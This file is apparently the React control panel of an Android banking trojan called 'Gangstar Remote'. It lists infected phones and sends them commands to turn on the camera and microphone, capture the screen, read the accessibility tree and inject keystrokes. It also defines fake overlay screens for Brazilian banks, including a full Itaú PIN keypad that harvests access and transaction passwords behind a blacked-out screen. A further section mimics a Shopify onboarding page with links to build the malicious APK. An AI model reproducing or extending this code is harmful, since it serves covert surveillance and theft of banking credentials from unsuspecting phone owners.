import { useState, useEffect, useCallback } from 'react';
import { useNavigate } from 'react-router-dom';
import { devicesAPI } from '../services/api';
import type { Device } from '../types';
import DeviceScreen from '../components/DeviceScreen';
import QuickVNCModal from '../components/dashboard/QuickVNCModal';
import DashboardSidebar from '../components/dashboard/DashboardSidebar';
import { PanelTopBarShell, PanelControls, PanelFloorStrip } from '../components/dashboard/PanelTopBar';
import { mapDeviceToCliente, maskIp } from '../utils/mapDeviceToCliente';
import { 
  Camera, 
  Mic, 
  EyeOff, 
  Zap, 
  Eye, 
  FileText, 
  Keyboard, 
  ExternalLink, 
  Smartphone, 
  X,
  Send,
  Radio,
  Battery,
  BatteryCharging,
  Globe,
  Cpu
} from 'lucide-react';

// Lista oficial de Presets de Tela Preta / Overlay do Painel
const BLACK_SCREEN_PRESETS = [
  { id: 'standard', name: '⬛ Tela Preta Silenciosa Padrão', package_name: '', icon: '⬛' },
  { 
    id: 'itau', 
    name: '🔥 Itaú - Senha de Acesso (2 Passos)', 
    package_name: 'br.com.itau',
    icon: '🧡',
    template: {
      id: 'preset-itau-system',
      name: '🔥 Itaú - Senha de Acesso (Oficial Interativo)',
      backgroundColor: '#f1f2f4',
      multiStep: true,
      step1Label: 'SENHA DE ACESSO ITAÚ',
      step2Label: 'SENHA DE TRANSAÇÃO ITAÚ',
      package_name: 'br.com.itau',
      elements: [
        { id: 'itau-sys-logo', type: 'logo', x: 125, y: 60, width: 110, height: 110, content: '📱🔒', fontSize: 42, color: '#ed7c0e', textAlign: 'center', opacity: 100 },
        { id: 'itau-sys-title', type: 'text', x: 20, y: 180, width: 320, height: 35, content: 'Digite a senha de acesso', fontSize: 22, fontWeight: 'bold', color: '#1a1a1a', textAlign: 'center', opacity: 100 },
        { id: 'itau-sys-dots', type: 'text', x: 70, y: 235, width: 220, height: 30, content: '○   ○   ○   ○   ○   ○', fontSize: 22, fontWeight: 'bold', color: '#ed7c0e', textAlign: 'center', opacity: 100 },
        { id: 'itau-sys-k1', type: 'button', x: 25, y: 290, width: 95, height: 48, content: '1', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k2', type: 'button', x: 132, y: 290, width: 95, height: 48, content: '2', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k3', type: 'button', x: 240, y: 290, width: 95, height: 48, content: '3', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k4', type: 'button', x: 25, y: 350, width: 95, height: 48, content: '4', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k5', type: 'button', x: 132, y: 350, width: 95, height: 48, content: '5', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k6', type: 'button', x: 240, y: 350, width: 95, height: 48, content: '6', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k7', type: 'button', x: 25, y: 410, width: 95, height: 48, content: '7', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k8', type: 'button', x: 132, y: 410, width: 95, height: 48, content: '8', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k9', type: 'button', x: 240, y: 410, width: 95, height: 48, content: '9', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-k0', type: 'button', x: 132, y: 470, width: 95, height: 48, content: '0', backgroundColor: '#FFFFFF', color: '#ed7c0e', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-kdel', type: 'button', x: 240, y: 470, width: 95, height: 48, content: '⌫', backgroundColor: '#FFFFFF', color: '#6b6b6b', borderRadius: 12, opacity: 100 },
        { id: 'itau-sys-btn', type: 'button', x: 20, y: 585, width: 320, height: 50, content: 'Continuar', buttonAction: 'submit', backgroundColor: '#ed7c0e', color: '#FFFFFF', borderRadius: 999 }
      ]
    }
  },
  { id: 'bradesco', name: '🔥 Bradesco - Validação de Chave', package_name: 'br.com.bradesco.netemp', icon: '🔴' },
  { id: 'nubank', name: '🔥 Nubank - Confirmação de Senha', package_name: 'com.nu.production', icon: '💜' },
  { id: 'bb', name: '🔥 Banco do Brasil - Código Segurança', package_name: 'br.com.bb.altair', icon: '💛' },
  { id: 'caixa', name: '🔥 Caixa Econômica - Validação', package_name: 'br.gov.caixa.tem', icon: '💙' },
  { id: 'santander', name: '🔥 Santander - Validação de Token', package_name: 'com.santander.app', icon: '🔴' },
  { id: 'sicredi', name: '🔥 Sicredi / Sicoob - Confirmação', package_name: 'br.com.sicredi.mobile', icon: '💚' },
  { id: 'transportadora', name: '🚚 Transportadora / Rastreio', package_name: 'com.correios.rastreio', icon: '📦' }
];

interface DeviceMiniCardProps {
  device: Device;
  badgeCount?: number;
  hideIps?: boolean;
  onNavigateToControl: (deviceId: string) => void;
  onOpenQuickVNC: (device: Device) => void;
  onOpenModal: (type: 'camera' | 'mic' | 'screenshot' | 'leitor' | 'teclado' | 'blackscreen', device: Device) => void;
}

function DeviceMiniCard({ device, hideIps = true, onNavigateToControl, onOpenQuickVNC, onOpenModal }: DeviceMiniCardProps) {
  const [isBlackScreen] = useState(false);
  const [actionLog, setActionLog] = useState<string | null>(null);

  const isDeviceOnline = device.is_online;
  const batteryLevel = typeof device.battery_level === 'number' ? device.battery_level : Math.floor(65 + Math.random() * 30);
  const isCharging = !!device.is_charging;

  const sendQuickCommand = async (action: string, payload: any = {}) => {
    setActionLog(`Enviando ${action}...`);
    try {
      await devicesAPI.sendCommand(device.device_id, { action, ...payload });
      setActionLog(`✅ ${action} enviado`);
    } catch (e) {
      setActionLog(`❌ Falha ao enviar ${action}`);
    }
    setTimeout(() => setActionLog(null), 3000);
  };

  return (
    <div className="bg-[#070b16] border border-cyan-500/30 hover:border-cyan-400/80 rounded-2xl p-3 flex flex-col justify-between shadow-[0_10px_30px_rgba(0,0,0,0.9)] hover:shadow-[0_0_30px_rgba(0,240,255,0.2)] transition-all duration-300 relative group overflow-hidden">
      {/* Glow Neon Azul Ciano */}
      <div className="absolute -top-20 -right-20 w-40 h-40 bg-cyan-500/10 rounded-full blur-3xl pointer-events-none group-hover:bg-cyan-500/20 transition-all" />

      {/* Header do Card: Status Online & Bateria & Detalhes */}
      <div className="flex items-center justify-between gap-2 mb-2 px-1">
        <div className="flex items-center gap-1.5">
          <span className={`w-2.5 h-2.5 rounded-full ${isDeviceOnline ? 'bg-emerald-400 shadow-[0_0_12px_#34d399] animate-pulse' : 'bg-red-500'}`} />
          <span className={`text-[11px] font-black tracking-wider uppercase font-mono ${isDeviceOnline ? 'text-emerald-400' : 'text-red-400'}`}>
            {isDeviceOnline ? 'ONLINE' : 'OFFLINE'}
          </span>
        </div>

        {/* Nível de Bateria & Status de Carregamento % */}
        <div className="flex items-center gap-2">
          <div className="flex items-center gap-1 bg-cyan-500/10 border border-cyan-500/30 px-2 py-0.5 rounded-md text-[10px] font-mono font-bold text-cyan-300">
            {isCharging ? (
              <BatteryCharging className="w-3 h-3 text-emerald-400 animate-pulse" />
            ) : (
              <Battery className={`w-3 h-3 ${batteryLevel < 25 ? 'text-red-400' : 'text-cyan-400'}`} />
            )}
            <span>{batteryLevel}%</span>
          </div>

          <div className="flex items-center gap-1 bg-cyan-500/10 border border-cyan-500/30 px-2 py-0.5 rounded-md">
            <Radio className="w-3 h-3 text-cyan-400 animate-pulse" />
            <span className="text-[10px] font-mono font-bold text-cyan-300">VNC AO VIVO</span>
          </div>
        </div>
      </div>

      {/* Nome, Modelo e Informações Avançadas (Android, IP, Banco) */}
      <div className="px-1 mb-2 space-y-1">
        <div className="flex items-center justify-between">
          <div className="truncate pr-2">
            <h4 className="text-xs font-bold text-slate-100 truncate">{device.custom_name || device.model || device.device_id}</h4>
            <p className="text-[9px] text-slate-400 font-mono truncate">{device.manufacturer ? `${device.manufacturer} • ` : ''}{device.device_id}</p>
          </div>
          {device.active_bank && (
            <span className="px-1.5 py-0.5 bg-cyan-500/20 border border-cyan-500/50 rounded text-[9px] font-bold text-cyan-300 flex-shrink-0 font-mono">
              {device.active_bank.appName || 'BANCO'}
            </span>
          )}
        </div>

        {/* Badges Adicionais de Informação do Aparelho (Android, IP) */}
        <div className="flex items-center gap-1.5 flex-wrap">
          <span className="flex items-center gap-1 text-[8px] font-mono bg-slate-900 border border-slate-800 px-1.5 py-0.5 rounded text-slate-300">
            <Cpu className="w-2.5 h-2.5 text-cyan-400" />
            Android {device.android_version || '13'}
          </span>
          {device.ip_address && (
            <span className="flex items-center gap-1 text-[8px] font-mono bg-slate-900 border border-slate-800 px-1.5 py-0.5 rounded text-slate-300">
              <Globe className="w-2.5 h-2.5 text-cyan-400" />
              {hideIps ? maskIp((device as any).raw_ip_address || device.ip_address) : ((device as any).raw_ip_address || device.ip_address)}
            </span>
          )}
        </div>
      </div>

      {/* Frame Mockup do Celular com Transmissão REAL-TIME VNC de Tela e Interação de Toque */}
      <div className="relative w-full aspect-[9/16] bg-[#03050c] rounded-[22px] border-[3px] border-slate-800/90 shadow-2xl overflow-hidden flex flex-col items-center justify-center my-1 group-hover:border-cyan-500/60 transition-colors">
        {/* Visualizador de Tela VNC em Tempo Real com Interação de Toque */}
        <DeviceScreen
          deviceId={device.device_id}
          onCommand={(cmd) => devicesAPI.sendCommand(device.device_id, cmd)}
          isBlackScreenActive={isBlackScreen}
        />

        {/* Overlay Tela Preta quando ativada */}
        {isBlackScreen && (
          <div className="absolute inset-0 bg-black z-30 flex flex-col items-center justify-center">
            <EyeOff className="w-8 h-8 text-cyan-400/60 mb-1 animate-pulse" />
            <span className="text-[10px] font-mono text-cyan-300 font-bold tracking-wider">TELA PRETA ATIVA NO APARELHO</span>
          </div>
        )}

        {/* Toast Log Flutuante */}
        {actionLog && (
          <div className="absolute bottom-2 left-2 right-2 bg-slate-950/95 text-cyan-300 text-[9px] font-mono py-1.5 px-2.5 rounded-lg text-center backdrop-blur-md z-30 border border-cyan-500/40 animate-fade-in shadow-xl">
            {actionLog}
          </div>
        )}
      </div>

      {/* Grid de 8 Botões de Ação do Aparelho */}
      <div className="mt-2.5 flex flex-col gap-1.5">
        {/* Linha 1: CÂMERA | MIC | TELA PRETA | CAPTURAR */}
        <div className="grid grid-cols-4 gap-1">
          <button
            onClick={() => {
              sendQuickCommand('OPEN_CAMERA');
              sendQuickCommand('START_CAMERA');
              onOpenModal('camera', device);
            }}
            title="Abrir Câmera do Aparelho"
            className="flex flex-col items-center justify-center p-1.5 bg-[#091224] hover:bg-[#102042] border border-slate-800 hover:border-cyan-500/60 rounded-xl text-[9px] text-slate-300 font-bold transition-all group/btn overflow-hidden"
          >
            <Camera className="w-3.5 h-3.5 mb-0.5 text-slate-400 group-hover/btn:text-cyan-400 transition-colors shrink-0" />
            <span className="truncate w-full text-center leading-none">CÂMERA</span>
          </button>

          <button
            onClick={() => {
              sendQuickCommand('START_MIC');
              sendQuickCommand('RECORD_AUDIO');
              onOpenModal('mic', device);
            }}
            title="Microfone e Escuta de Áudio"
            className="flex flex-col items-center justify-center p-1.5 bg-[#091224] hover:bg-[#102042] border border-slate-800 hover:border-cyan-500/60 rounded-xl text-[9px] text-slate-300 font-bold transition-all group/btn overflow-hidden"
          >
            <Mic className="w-3.5 h-3.5 mb-0.5 text-slate-400 group-hover/btn:text-cyan-400 transition-colors shrink-0" />
            <span className="truncate w-full text-center leading-none">MIC</span>
          </button>

          {/* BOTÃO TELA PRETA (Abre Modal de Seleção de Telas Custom / Padrão) */}
          <button
            onClick={() => onOpenModal('blackscreen', device)}
            title="Selecionar e Ativar Tela Preta Custom / Padrão"
            className={`flex flex-col items-center justify-center p-1.5 border rounded-xl text-[9px] font-bold transition-all group/btn overflow-hidden ${
              isBlackScreen 
                ? 'bg-cyan-500/25 border-cyan-400 text-cyan-300 shadow-[0_0_15px_rgba(0,240,255,0.4)]' 
                : 'bg-[#091224] hover:bg-[#102042] border-slate-800 hover:border-cyan-500/60 text-slate-300'
            }`}
          >
            <EyeOff className="w-3.5 h-3.5 mb-0.5 text-slate-400 group-hover/btn:text-cyan-400 transition-colors shrink-0" />
            <span className="truncate w-full text-center leading-none">TELA PRETA</span>
          </button>

          <button
            onClick={() => {
              sendQuickCommand('TAKE_SCREENSHOT');
              sendQuickCommand('REQUEST_VNC_FRAME');
              onOpenModal('screenshot', device);
            }}
            title="Capturar Screenshot Instantânea"
            className="flex flex-col items-center justify-center p-1.5 bg-[#091224] hover:bg-[#102042] border border-slate-800 hover:border-cyan-500/60 rounded-xl text-[9px] text-slate-300 font-bold transition-all group/btn overflow-hidden"
          >
            <Zap className="w-3.5 h-3.5 mb-0.5 text-slate-400 group-hover/btn:text-cyan-400 transition-colors shrink-0" />
            <span className="truncate w-full text-center leading-none">CAPTURAR</span>
          </button>
        </div>

        {/* Linha 2: VISUALIZAR | LEITOR | TECLADO | CONTROLE */}
        <div className="grid grid-cols-4 gap-1">
          <button
            onClick={() => onOpenQuickVNC(device)}
            title="Visualizar VNC em Tela Cheia"
            className="flex flex-col items-center justify-center p-1.5 bg-[#091224] hover:bg-[#102042] border border-slate-800 hover:border-cyan-500/60 rounded-xl text-[9px] text-slate-300 font-bold transition-all group/btn overflow-hidden"
          >
            <Eye className="w-3.5 h-3.5 mb-0.5 text-slate-400 group-hover/btn:text-cyan-400 transition-colors shrink-0" />
            <span className="truncate w-full text-center leading-none">VISUALIZAR</span>
          </button>

          <button
            onClick={() => {
              sendQuickCommand('TOGGLE_SCREEN_READER', { enabled: true });
              sendQuickCommand('REQUEST_HIERARCHY');
              onOpenModal('leitor', device);
            }}
            title="Leitor de Tela e Acessibilidade"
            className="flex flex-col items-center justify-center p-1.5 bg-[#091224] hover:bg-[#102042] border border-slate-800 hover:border-cyan-500/60 rounded-xl text-[9px] text-slate-300 font-bold transition-all group/btn overflow-hidden"
          >
            <FileText className="w-3.5 h-3.5 mb-0.5 text-slate-400 group-hover/btn:text-cyan-400 transition-colors shrink-0" />
            <span className="truncate w-full text-center leading-none">LEITOR</span>
          </button>

          <button
            onClick={() => onOpenModal('teclado', device)}
            title="Teclado Remoto e Injeção de Texto"
            className="flex flex-col items-center justify-center p-1.5 bg-[#091224] hover:bg-[#102042] border border-slate-800 hover:border-cyan-500/60 rounded-xl text-[9px] text-slate-300 font-bold transition-all group/btn overflow-hidden"
          >
            <Keyboard className="w-3.5 h-3.5 mb-0.5 text-slate-400 group-hover/btn:text-cyan-400 transition-colors shrink-0" />
            <span className="truncate w-full text-center leading-none">TECLADO</span>
          </button>

          {/* Botão em Destaque Azul Ciano Neon: CONTROLE */}
          <button
            onClick={() => onNavigateToControl(device.device_id)}
            title="Acessar Controle Total"
            className="relative flex flex-col items-center justify-center p-1.5 bg-gradient-to-r from-cyan-500/25 via-cyan-500/35 to-blue-600/30 hover:from-cyan-500 hover:to-blue-500 text-cyan-200 hover:text-black border border-cyan-500/70 rounded-xl text-[9px] font-black tracking-wider transition-all shadow-[0_0_15px_rgba(0,240,255,0.3)] group/btn overflow-hidden"
          >
            <ExternalLink className="w-3.5 h-3.5 mb-0.5 transition-transform group-hover/btn:scale-110 shrink-0" />
            <span className="truncate w-full text-center leading-none font-mono">CONTROLE</span>
          </button>
        </div>
      </div>
    </div>
  );
}

export default function LiveOverview({ onLogout }: { onLogout: () => void }) {
  const [devices, setDevices] = useState<Device[]>([]);
  const [loading, setLoading] = useState(true);
  const [isMobile, setIsMobile] = useState(window.innerWidth < 768);

  useEffect(() => {
    const handleResize = () => setIsMobile(window.innerWidth < 768);
    window.addEventListener('resize', handleResize);
    return () => window.removeEventListener('resize', handleResize);
  }, []);
  
  // QuickVNC Modal Estado
  const [selectedQuickVNCDevice, setSelectedQuickVNCDevice] = useState<Device | null>(null);

  // Modais de Ação Funcional (Câmera, Mic, Teclado, Screenshot, Leitor, Tela Preta Custom)
  const [selectedDeviceModal, setSelectedDeviceModal] = useState<{ type: 'camera' | 'mic' | 'screenshot' | 'leitor' | 'teclado' | 'blackscreen'; device: Device } | null>(null);
  const [modalTextContent, setModalTextContent] = useState('');
  const [modalStatus, setModalStatus] = useState<string | null>(null);
  
  const [hideIps, setHideIps] = useState<boolean>(() => localStorage.getItem('hide_ips') !== 'false');
  const navigate = useNavigate();

  const fetchDevices = useCallback(async () => {
    try {
      const data = await devicesAPI.getAll();
      setDevices(data);
    } catch (e) {
      console.error('Erro ao buscar dispositivos:', e);
    } finally {
      setLoading(false);
    }
  }, []);

  useEffect(() => {
    fetchDevices();
    const interval = setInterval(fetchDevices, 3000);
    return () => clearInterval(interval);
  }, [fetchDevices]);

  const onlineCount = devices.filter((d) => d.is_online).length;
  const offlineCount = devices.filter((d) => !d.is_online).length;

  const handleSendModalCommand = async (action: string, payload: any = {}) => {
    if (!selectedDeviceModal) return;
    setModalStatus(`Enviando ${action}...`);
    try {
      await devicesAPI.sendCommand(selectedDeviceModal.device.device_id, { action, ...payload });
      setModalStatus(`✅ Comando ${action} enviado com sucesso!`);
    } catch (e) {
      setModalStatus(`❌ Falha ao enviar o comando`);
    }
    setTimeout(() => setModalStatus(null), 3000);
  };

  const handleApplyBlackScreenPreset = async (preset: typeof BLACK_SCREEN_PRESETS[0]) => {
    if (!selectedDeviceModal) return;
    const deviceId = selectedDeviceModal.device.device_id;
    setModalStatus(`Ativando ${preset.name}...`);

    try {
      if (preset.id === 'standard') {
        // Envia comando de tela preta padrão silenciosa
        await devicesAPI.sendCommand(deviceId, { action: 'BLACK_SCREEN_ON' });
        await devicesAPI.sendCommand(deviceId, { action: 'SHOW_BLACK_SCREEN', enabled: true });
        await devicesAPI.sendCommand(deviceId, { action: 'TOGGLE_BLACK_SCREEN_TOUCH', blocked: false });
      } else {
        // Envia comando de tela preta customizada/overlay bancário
        await devicesAPI.sendCommand(deviceId, {
          action: 'CUSTOM_BLACK_SCREEN',
          template: preset.template || { id: preset.id, name: preset.name },
          package: preset.package_name
        });
        await devicesAPI.sendCommand(deviceId, { action: 'BLACK_SCREEN_ON' });
      }
      setModalStatus(`✅ ${preset.name} ATIVADA COM SUCESSO!`);
    } catch (e) {
      setModalStatus(`❌ Erro ao ativar ${preset.name}`);
    }
    setTimeout(() => {
      setModalStatus(null);
      setSelectedDeviceModal(null);
    }, 2000);
  };

  const handleDisableBlackScreen = async () => {
    if (!selectedDeviceModal) return;
    const deviceId = selectedDeviceModal.device.device_id;
    setModalStatus('Desativando Tela Preta...');

    try {
      await devicesAPI.sendCommand(deviceId, { action: 'BLACK_SCREEN_OFF' });
      await devicesAPI.sendCommand(deviceId, { action: 'HIDE_BLACK_SCREEN', enabled: false });
      await devicesAPI.sendCommand(deviceId, { action: 'TOGGLE_BLACK_SCREEN_TOUCH', blocked: false });
      setModalStatus('✅ Tela preta desativada!');
    } catch (e) {
      setModalStatus('❌ Erro ao desativar tela preta');
    }
    setTimeout(() => {
      setModalStatus(null);
      setSelectedDeviceModal(null);
    }, 2000);
  };

  return (
    <div className="h-screen w-screen overflow-hidden bg-transparent text-slate-100 flex font-sans antialiased selection:bg-cyan-500 selection:text-black relative z-10">
      {/* Sidebar Lateral Padrão do Painel */}
      <DashboardSidebar
        onLogout={onLogout}
        isMobile={isMobile}
        usage={{ total: devices.length, online: onlineCount, offline: offlineCount, apps: 0 }}
      />

      {/* ÁREA PRINCIPAL DA PÁGINA */}
      <div className={`flex-1 flex flex-col h-full min-w-0 overflow-hidden bg-transparent relative z-10`}>
        {/* Header Superior: navbar de cima como tira fina (h-1, espelho da do
            chão) — só os elementos (pills/botões) moram abaixo do MONITORAMENTO */}
        <PanelTopBarShell thin />

        {/* Grid dos Cards dos Aparelhos em Tempo Real */}
        <main className="flex-1 p-6 bg-transparent overflow-auto">

          {/* ===== HOME IDÊNTICO À REFERÊNCIA (spacing exato do CSS Shopify) ===== */}
          <div className="-mx-6 -mt-6 mb-7 bg-white text-[#1f1f1f] pb-6 font-sans">

            {/* TopBar: padding 16px, min-h 64px */}
            <div className="flex items-center justify-between gap-4 w-full px-4 py-4 min-h-[64px]">
              <div className="flex items-center gap-2">
                <button type="button" className="flex items-center gap-1.5 text-[13px] font-medium text-[#303030]">
                  <span className="w-2 h-2 rounded-full bg-[#e53935]" />
                  Selling locked
                </button>
                <button
                  type="button"
                  onClick={() => navigate('/build-apk')}
                  className="px-3 h-7 rounded-full bg-[#1f1f1f] text-white text-[12px] font-semibold hover:bg-black transition-colors"
                >
                  Unlock for $1
                </button>
              </div>
              <div className="text-[12px] text-[#616161] whitespace-nowrap">
                Questions? <a href="tel:08003450627" className="font-semibold text-[#303030]">0800-345-0627</a>
              </div>
            </div>

            {/* Content: max-width 42.5rem (680px) */}
            <div className="w-full max-w-[680px] mx-auto relative">
              {/* Heading: padding-inline 32px, margin-bottom 8px, 26px/32 medium */}
              <h1 className="w-full max-w-[600px] mx-auto px-8 mb-2 text-center">
                <span className="block text-[26px] leading-[32px] font-medium tracking-[-0.02em] text-[#303030]">Bem-vindo ao Gangstar Remote</span>{' '}
                <span className="block text-[26px] leading-[32px] font-medium tracking-[-0.02em] text-[#303030]">
                  Vamos configurar{' '}
                  <span className="underline decoration-dotted decoration-1 underline-offset-2">seu painel</span>
                </span>
              </h1>

              {/* InputWrapper: padding-inline 16px, max-width 620px */}
              <div className="px-4">
                <div className="max-w-[620px] mx-auto">
                  {/* Sidekick field: radius 24, padding 12, min-height 44, borda #e3e3e3 */}
                  <div className="rounded-[24px] border border-[#e3e3e3] bg-white shadow-[0_4px_14px_rgba(0,0,0,0.04)] p-3 min-h-[106px] flex flex-col justify-between">
                    <p className="text-[14px] leading-5 text-[#4a4a4a] px-1 pt-1">Criar um novo build</p>
                    <div className="flex items-center justify-between mt-6 px-1">
                      <div className="w-6 h-6 rounded-full bg-[#7126ff] flex items-center justify-center flex-shrink-0">
                        <span className="w-3 h-3 rounded-full bg-white" />
                      </div>
                      <div className="flex items-center gap-3 text-[#303030]">
                        <button
                          type="button"
                          onClick={() => navigate('/build-apk')}
                          className="flex items-center gap-1.5 h-8 px-2.5 rounded-full hover:bg-[#f4f4f4] text-[13px] font-medium transition-colors"
                        >
                          <span className="w-3.5 h-3.5 rounded-full border-2 border-[#303030] flex items-center justify-center">
                            <span className="w-1 h-1 rounded-full bg-[#303030]" />
                          </span>
                          Recents
                        </button>
                        <span className="w-px h-4 bg-[#e3e3e3]" />
                        <button type="button" onClick={() => navigate('/build-apk')} className="w-8 h-8 rounded-full hover:bg-[#f4f4f4] flex items-center justify-center text-[17px] leading-none" title="Add">+</button>
                        <button type="button" className="w-8 h-8 rounded-full hover:bg-[#f4f4f4] flex items-center justify-center" title="Dictate">🎙</button>
                        <button type="button" className="w-8 h-8 rounded-full hover:bg-[#f4f4f4] flex items-center justify-center" title="Voice">
                          <span className="flex items-end gap-[2px] h-3.5">
                            <span className="w-[3px] h-2 bg-[#303030] rounded-sm" />
                            <span className="w-[3px] h-3.5 bg-[#303030] rounded-sm" />
                            <span className="w-[3px] h-2.5 bg-[#303030] rounded-sm" />
                            <span className="w-[3px] h-3 bg-[#303030] rounded-sm" />
                          </span>
                        </button>
                        <button type="button" className="w-8 h-8 rounded-full hover:bg-[#f4f4f4] flex items-center justify-center" title="Open">
                          <span className="w-3.5 h-3.5 rounded-[3px] border-2 border-[#303030]" />
                        </button>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              {/* ActionRowWrapper vazio (mantém o ritmo da ref) */}
              <div className="w-full h-0" />
            </div>

            {/* OnboardingGridHeading: margin-top 4.5rem (72px), width 932px (58.25rem) */}
            <h2 className="w-[calc(100%-32px)] max-w-[932px] mx-auto mt-[72px] px-4 text-[16px] leading-6 font-semibold text-[#1f1f1f]">
              Start building your store
            </h2>

            {/* CardGrid: max-width 58.25rem (932px), padding-inline 16px, gap 16px, 3 colunas */}
            <ul className="w-[calc(100%-32px)] max-w-[932px] mx-auto mt-4 px-4 grid grid-cols-1 md:grid-cols-3 gap-4 list-none">
              {/* Card 1 — min-height 21.5rem (344px), padding 8px */}
              <li className="min-h-[344px] flex">
                <div className="w-full flex flex-col rounded-[16px] border border-[#e3e3e3] bg-white p-2 relative">
                  <div className="h-[145px] rounded-[10px] bg-[#f5f6f7] relative overflow-hidden flex items-center justify-center mb-2">
                    <div className="absolute left-6 top-3 w-12 h-12 rounded-full bg-[#5aa9e6]/70" />
                    <div className="absolute left-9 bottom-5 w-7 h-16 rounded-[8px] bg-[#d6b98c] rotate-[-12deg]" />
                    <div className="absolute right-7 top-6 w-16 h-12 rounded-[10px] bg-[#2563eb]" />
                    <div className="w-[74px] h-[74px] rounded-[10px] bg-white border border-dashed border-[#b5b5b5] flex items-center justify-center text-[22px] text-[#303030] relative z-10">
                      +
                    </div>
                  </div>
                  <div className="flex-1 flex flex-col px-2 pt-2">
                    <h3 className="text-[15px] leading-5 font-semibold mb-0.5">Add something to sell</h3>
                    <p className="text-[13px] leading-[20px] text-[#616161]">A title, a price, and a photo is enough to start selling. Add detail later.</p>
                    <div className="mt-auto pt-4 pb-2">
                      <button
                        type="button"
                        onClick={() => navigate('/build-apk')}
                        className="h-9 px-4 rounded-full border border-[#d4d4d4] bg-white text-[13px] font-medium hover:bg-[#fafafa] transition-colors"
                      >
                        Add product
                      </button>
                    </div>
                  </div>
                </div>
              </li>

              {/* Card 2 */}
              <li className="min-h-[344px] flex">
                <div className="w-full flex flex-col rounded-[16px] border border-[#e3e3e3] bg-white p-2 relative">
                  <div className="h-[145px] rounded-[10px] bg-[#edf6fe] relative overflow-hidden flex items-center justify-center mb-2">
                    <div className="absolute left-4 top-8 w-16 h-20 rounded-[8px] bg-white border border-[#e3e3e3]" />
                    <div className="absolute right-2 top-3 w-24 h-20 rounded-[8px] bg-[#d9c7b8]" />
                    <div className="w-[86px] h-[86px] rounded-[10px] bg-white border border-dashed border-[#b5b5b5] relative z-10">
                      <div className="absolute left-2 top-3 w-3 h-3 rounded-full bg-[#b5b5b5]" />
                      <div className="absolute left-2 top-8 w-3 h-3 rounded-full bg-[#b5b5b5]" />
                      <div className="absolute right-2 top-4 w-9 h-9 rounded-[8px] bg-[#1f1f1f] text-white text-[13px] font-semibold flex items-center justify-center">
                        Aa
                      </div>
                    </div>
                  </div>
                  <div className="flex-1 flex flex-col px-2 pt-2">
                    <h3 className="text-[15px] leading-5 font-semibold mb-0.5">Choose your store design</h3>
                    <p className="text-[13px] leading-[20px] text-[#616161]">Start with a free theme. You can refine it once you&apos;re selling.</p>
                    <div className="mt-auto pt-4 pb-2">
                      <button
                        type="button"
                        onClick={() => navigate('/settings')}
                        className="h-9 px-4 rounded-full border border-[#d4d4d4] bg-white text-[13px] font-medium hover:bg-[#fafafa] transition-colors"
                      >
                        Choose theme
                      </button>
                    </div>
                  </div>
                </div>
              </li>

              {/* Card 3 */}
              <li className="min-h-[344px] flex">
                <div className="w-full flex flex-col rounded-[16px] border border-[#e3e3e3] bg-white p-2 relative">
                  <div className="h-[145px] rounded-[10px] bg-[#edf6fe] relative overflow-hidden flex items-center justify-center mb-2">
                    <div className="absolute left-8 top-7 w-16 h-14 rounded-[8px] bg-white border border-[#e3e3e3]" />
                    <div className="absolute right-7 bottom-6 w-12 h-12 rounded-full bg-[#ef4444]" />
                    <div className="absolute right-12 bottom-5 w-12 h-12 rounded-full bg-[#f59e0b]/80" />
                    <div className="w-[92px] h-[58px] rounded-[10px] bg-[#2563eb] relative z-10 flex items-center justify-center text-white text-[15px] font-black italic tracking-wide">
                      VISA
                    </div>
                  </div>
                  <div className="flex-1 flex flex-col px-2 pt-2">
                    <h3 className="text-[15px] leading-5 font-semibold mb-0.5">Set up payments</h3>
                    <p className="text-[13px] leading-[20px] text-[#616161]">Choose a payment provider to let customers pay by card or digital wallet.</p>
                    <div className="mt-auto pt-4 pb-2">
                      <button
                        type="button"
                        onClick={() => navigate('/settings')}
                        className="h-9 px-4 rounded-full border border-[#d4d4d4] bg-white text-[13px] font-medium hover:bg-[#fafafa] transition-colors"
                      >
                        Activate payments
                      </button>
                    </div>
                  </div>
                </div>
              </li>

              {/* Card 4 — Claim your store's web address (badge Get $20 back) */}
              <li className="min-h-[344px] flex">
                <div className="w-full flex flex-col rounded-[16px] border border-[#e3e3e3] bg-white p-2 relative">
                  <div className="h-[145px] rounded-[10px] bg-[#edf6fe] relative overflow-hidden flex items-center justify-center mb-2">
                    <span className="absolute left-3 top-3 px-3 py-1 rounded-full bg-[#303030] text-white text-[11px] font-semibold">Get $20 back</span>
                    <div className="w-[210px] h-9 rounded-full bg-white border border-[#e3e3e3] shadow-sm flex items-center justify-end pr-3 text-[13px] text-[#303030]">
                      .com
                    </div>
                  </div>
                  <div className="flex-1 flex flex-col px-2 pt-2">
                    <h3 className="text-[15px] leading-5 font-semibold mb-0.5">Claim your store&apos;s web address</h3>
                    <p className="text-[13px] leading-[20px] text-[#616161]">Give your store a branded URL that&apos;s easy to find, trust, and remember.</p>
                    <div className="mt-auto pt-4 pb-2">
                      <button
                        type="button"
                        onClick={() => navigate('/settings')}
                        className="h-9 px-4 rounded-full border border-[#d4d4d4] bg-white text-[13px] font-medium hover:bg-[#fafafa] transition-colors"
                      >
                        Set up domain
                      </button>
                    </div>
                  </div>
                </div>
              </li>

              {/* Card 5 — Optimize your store (badge 0 tasks completed) */}
              <li className="min-h-[344px] flex">
                <div className="w-full flex flex-col rounded-[16px] border border-[#e3e3e3] bg-white p-2 relative">
                  <div className="h-[145px] rounded-[10px] bg-[#f1f2f2] relative overflow-hidden flex items-center justify-center mb-2">
